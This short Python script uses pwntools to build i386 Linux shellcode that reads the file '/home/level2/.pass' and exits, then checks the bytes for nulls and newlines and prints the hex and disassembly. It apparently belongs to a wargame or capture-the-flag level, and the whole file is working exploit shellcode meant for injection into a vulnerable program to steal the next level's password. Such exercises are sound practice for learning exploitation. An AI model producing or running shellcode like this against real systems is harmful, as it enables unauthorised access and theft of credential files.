#!/usr/bin/env python3
from pwn import *
context.arch='i386'; context.os='linux'
sc = shellcraft.i386.linux.cat('/home/level2/.pass')
sc += shellcraft.i386.linux.exit(0)
b=asm(sc)
print('len', len(b), 'nulls', b.count(b'\x00'), 'newlines', b.count(b'\x0a'))
print(enhex(b))
print(disasm(b))
